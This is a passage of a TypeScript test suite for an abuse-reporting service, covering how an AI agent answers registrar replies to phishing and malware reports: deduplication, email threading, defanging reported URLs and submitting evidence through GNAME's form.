			textBody: options.replyText ?? "Please provide a screenshot and URL evidence showing the phishing login page.",
			messageId: "<more-info-2@nicenic.net>",
			inReplyTo: "<outbound-initial@reply.phishing.support>",
			references: ["<outbound-initial@reply.phishing.support>"],
			mailbox: "INBOX",
			uidValidity: 1,
			uid: Number(route.id % 1_000_000n) + 11,
			rawMime: { name: "more-info.eml", buffer: Buffer.from("Subject: more info\r\n\r\nPlease provide evidence.") },
			attachments: [],
		});
		await AbuseRepository.setMailClassification(reply.id, options.state ?? "needs_more_information", "Asked for screenshot.");
		return { reportId: report.reportId, route, replyId: reply.id };
	}

	test("a delayed automatic decision cannot double-answer a question the operator already approved", async () => {
		const { listProviderTasks } = await import("../approval/provider_tasks");
		const { approveProviderAnswer, previewProviderAnswer } = await import("../approval/answer");
		const { route, replyId } = await genericEmailRoute();
		const [task] = await listProviderTasks();
		const ref = { routeId: route.id, key: task!.key };
		const text = "Reviewed at 12:00 UTC.";
		const preview = await previewProviderAnswer(ref, text);
		await approveProviderAnswer(ref, text, preview.revision);
		const { sent, send } = recordingSend();
		const { model, inputs } = scripted([call("answer", { text: "A duplicate.", attachments: [], summary: "Duplicate" })]);
		expect(await followUpProviderDecision({ routeId: route.id, state: "needs_more_information", messageId: replyId }, { model, tools, send })).toBe("skipped");
		expect(inputs).toHaveLength(0);
		expect(sent).toHaveLength(0);
	});

	test("replies in-thread on a generic email route with attachments, threading headers, and same-domain recipient, and guards against loops", async () => {
		const { reportId, route, replyId } = await genericEmailRoute();
		const { sent, send } = recordingSend();
		const answerText = "Hello NiceNIC,\n\nAttached is the screenshot of the active phishing page at https://studiofork.net/login.\n\nThank you,\nphishing.support";
		const { model, inputs } = scripted([
			call("answer", { text: answerText, attachments: ["capture.png"], summary: "Sent requested screenshot and active URL." }),
		]);

		expect(await followUpProviderDecision(
			{ routeId: route.id, state: "needs_more_information", detail: "Asked for screenshot.", messageId: replyId },
			{ model, tools, send },
		)).toBe("sent");

		const context = JSON.parse(((inputs[0]![0] as { content: Array<{ text: string }> }).content[0]!).text);
		expect(context.provider).toBe("NiceNIC");
		expect(context.channel).toEqual({
			kind: "email",
			to: "ticket-42@nicenic.net",
			subject: "Re: [Ticket #42] Re: Phishing report for studiofork.net [CASE-123]",
		});
		expect(context.correspondence).toHaveLength(3);
		expect(context.correspondence[2].text).toContain("Please provide a screenshot");
		expect(context.attachableFiles).toContainEqual({ name: "capture.png", mimeType: "image/png" });

		expect(sent).toHaveLength(1);
		expect(sent[0]).toMatchObject({
			recipient: "ticket-42@nicenic.net",
			subject: "Re: [Ticket #42] Re: Phishing report for studiofork.net [CASE-123]",
			body: answerText,
			replyAddress: "abuse-nicenic-token@reply.phishing.support",
			inReplyTo: "<more-info-2@nicenic.net>",
			references: ["<outbound-initial@reply.phishing.support>", "<more-info-2@nicenic.net>"],
			correlationKey: `decision-follow-up:${route.id.toString()}:needs_more_information`,
		});
		expect(sent[0]!.attachments!.map(({ filename }) => filename)).toEqual(["capture.png"]);
		expect((await AbuseRepository.listEvents(reportId)).find((event) => event.eventType === "provider_decision.followed_up")?.data).toMatchObject({
			state: "needs_more_information",
			to: "ticket-42@nicenic.net",
			summary: "Sent requested screenshot and active URL.",
		});

		// Record the sent outbound message so the loop guard observes it and skips any repeat.
		const run = (await AbuseRepository.getLatestProviderRunForRoute(route.id))!;
		const rawId = await AbuseRepository.saveArtifact({ reportId, routeId: route.id, runId: run.id, name: "reply.eml", kind: "outbound_mail_mime", mimeType: "message/rfc822", buffer: Buffer.from("x") });
		await AbuseRepository.createOutboundMail({
			reportId,
			routeId: route.id,
			runId: run.id,
			fromAddress: "support@phishing.support",
			toAddresses: ["ticket-42@nicenic.net"],
			subject: sent[0]!.subject,
			textBody: answerText,
			messageId: "<decision-reply@reply.phishing.support>",
			replyAddress: "abuse-nicenic-token@reply.phishing.support",
			correlationKey: sent[0]!.correlationKey,
			rawArtifactId: rawId,
			attachmentArtifactIds: [],
		});
		const never = scripted();
		expect(await followUpProviderDecision({ routeId: route.id, state: "needs_more_information", messageId: replyId }, { model: never.model, tools, send })).toBe("skipped");
		expect(never.inputs).toHaveLength(0);
	});

	test("falls back to route.verifiedEmail when inbound sender is no-reply or off-domain", async () => {
		const offDomain = await genericEmailRoute({ replyFrom: "support@zendesk.com" });
		const firstSend = recordingSend();
		const { model: m1 } = scripted([call("answer", { text: "Here is the evidence.", attachments: [], summary: "Replied." })]);
		expect(await followUpProviderDecision({ routeId: offDomain.route.id, state: "needs_more_information", messageId: offDomain.replyId }, { model: m1, tools, send: firstSend.send })).toBe("sent");
		expect(firstSend.sent[0]?.recipient).toBe("abuse@nicenic.net");

		const noReply = await genericEmailRoute({ replyFrom: "no-reply@nicenic.net" });
		const secondSend = recordingSend();
		const { model: m2 } = scripted([call("answer", { text: "Here is the evidence.", attachments: [], summary: "Replied." })]);
		expect(await followUpProviderDecision({ routeId: noReply.route.id, state: "needs_more_information", messageId: noReply.replyId }, { model: m2, tools, send: secondSend.send })).toBe("sent");
		expect(secondSend.sent[0]?.recipient).toBe("abuse@nicenic.net");
	});

	test("sends nothing when the agent decides do_not_answer on a generic email route, and skips unsupported states", async () => {
		const { reportId, route, replyId } = await genericEmailRoute({ state: "rejected", replyText: "We are not the host for this domain." });
		const { sent, send } = recordingSend();

		expect(await followUpProviderDecision({ routeId: route.id, state: "acknowledged" }, { model: scripted().model, tools, send })).toBe("skipped");

		const { model } = scripted([call("do_not_answer", { reason: "Provider is right; nothing new to add." })]);
		expect(await followUpProviderDecision({ routeId: route.id, state: "rejected", detail: "Not the host.", messageId: replyId }, { model, tools, send })).toBe("skipped");
		expect(sent).toEqual([]);
		expect((await AbuseRepository.listEvents(reportId)).find((event) => event.eventType === "provider_decision.not_answered")?.data).toMatchObject({
			state: "rejected",
			reason: "Provider is right; nothing new to add.",
		});

		const again = scripted();
		expect(await followUpProviderDecision({ routeId: route.id, state: "rejected", messageId: replyId }, { model: again.model, tools, send })).toBe("skipped");
		expect(again.inputs).toHaveLength(0);
	});

	test("defangs follow-up mail and sets defangReportedHosts when a provider rejects our email as suspicious, and instructs the agent to match the responder's language", async () => {
		const { route, replyId } = await genericEmailRoute({
			state: "rejected",
			replyFrom: "abuse@nicenic.net",
			replySubject: "[Abuse@15900224] Abuse report for studiofork.net",
			replyText: "Vážený zákazníku, tato zpráva byla vyhodnocena jako podezřelá a uzavřena. --------------------------- Dear Customer, We have received your email message, our ID: [Abuse@15900224], but your meessage was evaluated as suspicious and closed.",
		});
		const { sent, send } = recordingSend();
		const captured: { instructions?: string } = {};
		const { model: baseModel, inputs } = scripted([
			call("answer", {
				text: "Dobrý den,\n\nprosíme o znovuotevření tiketu [Abuse@15900224]. Stránka https://studiofork.net/login je stále aktivní.\n\nS pozdravem,\nphishing.support",
				attachments: ["capture.png"],
				summary: "Asked the registrar in Czech to reopen the ticket with defanged links.",
			}),
		]);
		const model: DecisionAgentModel = async (req) => {
			captured.instructions = req.instructions;
			return baseModel(req);
		};

		expect(await followUpProviderDecision(
			{ routeId: route.id, state: "rejected", detail: "Message was evaluated as suspicious and closed.", messageId: replyId },
			{ model, tools, send },
		)).toBe("sent");

		const context = JSON.parse(((inputs[0]![0] as { content: Array<{ text: string }> }).content[0]!).text);
		expect(context.defangReportedHosts).toBe(true);
		expect(captured.instructions).toContain("same language the responder used");
		expect(captured.instructions).toContain("defang every reported domain and URL");

		expect(sent).toHaveLength(1);
		expect(sent[0]!.subject).toBe("Re: [Abuse@15900224] Abuse report for studiofork . net");
		expect(sent[0]!.body).toContain("studiofork . net/login");
		expect(sent[0]!.body).not.toContain("https://studiofork.net");
		expect(sent[0]!.attachments!.map((file) => file.filename)).toEqual(["capture.png"]);
	});

	test("answers GNAME's supplement request through GNAME's supplement form with inboundMessages once a token link is present, and skips without one", async () => {
		const request = await validateAbuseReportRequest({
			targets: ["jdaram.com"],
			allegationCategory: "malware",
			description: "Drive-by exploit loader in hidden 0x0 frame.",
			observedUrls: [{ target: "jdaram.com", urls: ["https://jdaram.com/gooll/gooll.html"] }],
		});
		const report = await AbuseRepository.createReport({ request, reporter: {} });
		const [target] = await AbuseRepository.listTargets(report.reportId);
		const route = await AbuseRepository.upsertResolvedRoute(target!.id, {
			routeKey: "provider_submission:gname",
			providerRegistryKey: "gname",
			providerDisplayName: "GNAME Abuse Complaint",
			routeType: "provider_submission",
			resolverProvenance: { source: "test" },
			resolutionSnapshot: { source: "test" },
			status: "verified",
		});
		const run = await AbuseRepository.createProviderRun({ routeId: route.id, providerPayload: {}, correlationKey: `gname:${route.id.toString()}` });
		await AbuseRepository.settleProviderRun({ runId: run.id, executionStatus: "completed", routeStatus: "submitted", confirmationId: "GW2026120620097055", submittedTargets: ["jdaram.com"] });

		const submitted: DecisionAnswer[] = [];
		const { gnameProvider } = await import("../providers/gname");
		const providerFor = () => ({
			...gnameProvider,
			noticeChannel: {
				...gnameProvider.noticeChannel!,
				submit: async (answer: DecisionAnswer, markSending: () => Promise<void>) => {
					await markSending();
					submitted.push(answer);
				},
			},
		}) as ProviderSubmissionProvider;

		// Without a token email, followUpProviderDecision skips before invoking the model.
		const uncalled = scripted();
		expect(await followUpProviderDecision({ routeId: route.id, state: "needs_more_information" }, { model: uncalled.model, tools, providerFor })).toBe("skipped");
		expect(uncalled.inputs).toHaveLength(0);

		const tokenUrl = "https://www.gname.com/abuse/token/NjE4YTJWY2hPbWxscEI4YXU1ZjNqNmdWWmdyK25odUJNdkJ6SWs4ZUovNDM4Y1ZNVlRJSzJyaDBwZVhiVDUwZ3EwNysyaHR2S1E=";
		const { id: noticeId } = await AbuseRepository.persistInboundMailWithArtifacts({
			reportId: report.reportId,
			routeId: route.id,
			kind: "notification",
			fromAddress: "gname@gname.net",
			toAddresses: ["chrome_hedger.4f@icloud.com"],
			subject: "GNAME: Abuse Complaint Processing Notice",
			textBody: `Your abuse report case (No.GW2026120620097055) needs evidence: ${tokenUrl}`,
			messageId: "<gname-decision-test@alibaba.com>",
			mailbox: "INBOX",
			uidValidity: 1,
			uid: 9101,
			rawMime: { name: "gname.eml", buffer: Buffer.from(`Subject: GNAME\r\n\r\n${tokenUrl}`) },
			attachments: [],
		});

		const hiddenFrameBytes = Buffer.from(JSON.stringify({ url: "https://jdaram.com/gooll/gooll.html", sha256: "a".repeat(64), size: 1200, source: "eval(stage);" }));
		await AbuseRepository.saveArtifact({ reportId: report.reportId, name: "hidden-frame-aaaaaaaaaaaaaaaa.json", kind: "user_evidence_original", mimeType: "application/json", buffer: hiddenFrameBytes });

		const { model, inputs } = scripted(
			[call("read_case_capture", { name: "hidden-frame-aaaaaaaaaaaaaaaa.json" })],
			[call("recheck_page", { url: "https://jdaram.com/gooll/gooll.html", device: "case" })],
			[call("answer", { text: "Attached is the fresh screenshot and technical details for GW2026120620097055.", attachments: ["recheck-2.png"], summary: "Supplied fresh screenshot and technical statement." })],
		);
		expect(await followUpProviderDecision({ routeId: route.id, state: "needs_more_information", detail: "Requested screenshots.", messageId: noticeId }, { model, tools, providerFor })).toBe("sent");
		expect(submitted).toHaveLength(1);
		expect(submitted[0]).toMatchObject({
			confirmationId: "GW2026120620097055",
			reportedUrls: ["https://jdaram.com/gooll/gooll.html"],
			body: "Attached is the fresh screenshot and technical details for GW2026120620097055.",
			inboundMessages: [`Your abuse report case (No.GW2026120620097055) needs evidence: ${tokenUrl}`],
		});
		// Form channels automatically receive structured hidden-frame JSON evidence alongside screenshots so PNG/PDF renders include it.
		expect(submitted[0]!.attachments.map((file) => file.filename)).toEqual(["recheck-2.png", "hidden-frame-aaaaaaaaaaaaaaaa.json"]);
		// The agent could read hidden-frame JSON directly via read_case_capture.
		const toolOutput = JSON.stringify(inputs[1]);
		expect(toolOutput).toContain("eval(stage);");
	});
});
